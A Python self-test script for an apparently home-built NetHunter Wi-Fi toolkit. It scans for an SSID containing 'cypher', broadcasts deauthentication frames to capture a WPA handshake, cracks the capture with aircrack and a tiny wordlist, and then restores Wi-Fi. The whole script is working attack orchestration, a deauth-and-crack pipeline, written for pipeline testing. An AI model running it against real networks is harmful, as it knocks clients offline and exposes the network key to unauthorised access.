import os, glob, time
from importlib.machinery import SourceFileLoader
nx = SourceFileLoader("nexhunt", "/usr/local/bin/nexhunt").load_module()

REPORT = "/sdcard/nethunter/cypher-test.txt"
lines = []
def out(s=""):
    print(s); lines.append(str(s))
def flush():
    try:
        with open(REPORT, "w") as f:
            f.write("\n".join(lines) + "\n")
    except OSError:
        pass
def dump_pids():
    r = []
    for p in os.listdir("/proc"):
        if p.isdigit():
            try:
                if open("/proc/%s/comm" % p).read().strip() == "tcpdump":
                    r.append(p)
            except OSError:
                pass
    return r or "none"

nx._apply_phone_timezone()
out("=== cypher handshake test  %s ===" % time.strftime("%Y-%m-%d %H:%M:%S %Z"))
nx.monitor_on()

# scan 2.4GHz twice to catch beacons + clients
aps, clients = {}, {}
for i in range(2):
    a, c = nx.scan(channels=range(1, 12), dwell=2)
    aps.update(a); clients.update(c)
out("2.4GHz: %d APs, %d clients seen" % (len(aps), len(clients)))

target = None
for bssid, info in aps.items():
    if "cypher" in (info.get("ssid") or "").lower():
        target = {"bssid": bssid, "channel": int(info["channel"]), "ssid": info["ssid"]}
        break
if not target:
    out("cypher NOT on 2.4GHz. SSIDs: %s" %
        sorted(set((i.get("ssid") or "?") for i in aps.values())))
    flush(); raise SystemExit(0)

out("cypher found: bssid=%s ch=%s" % (target["bssid"], target["channel"]))
flush()

# handshake capture (deauth broadcast on cypher's channel)
out("\ncapturing handshake (deauth, up to 50s)...")
t0 = time.time()
pcap = nx.capture_handshake(target, timeout_s=50, deauth_burst=24)
dt = int(time.time() - t0)
if pcap and os.path.exists(pcap):
    out("CAPTURED in %ds -> %s (%d bytes)" % (dt, pcap, os.path.getsize(pcap)))
    nx.log_event("handshake", "saved", channel=target["channel"], path=pcap)
else:
    out("no complete 4-way in %ds (need a device connected to cypher to reconnect)" % dt)
    nx.log_event("handshake", "none", channel=target["channel"])
out("tcpdump lingering: %s | scratch leaks: %s" %
    (dump_pids(), glob.glob("/tmp/nexhunt_hs_*") or "none"))
flush()

# crack pipeline (small list; verifies aircrack runs + EAPOL detection)
if pcap and os.path.exists(pcap):
    out("\ncrack pipeline...")
    wl = "/root/_wl.txt"
    open(wl, "w").write("\n".join(["password","12345678","cypher123","testtest","hunter2"]) + "\n")
    key = nx.crack(pcap, wl)
    out("aircrack ran; key: %s" % (repr(key) if key else "not in tiny list (pipeline OK)"))
    nx.log_event("crack", "key" if key else "nokey", path=pcap)
    os.remove(wl)
    flush()

out("\nrestoring wifi...")
r = nx.restore_wifi()
out("restore: %s" % " -> ".join(r["states"]))
out("=== done; report at %s ===" % REPORT)
flush()
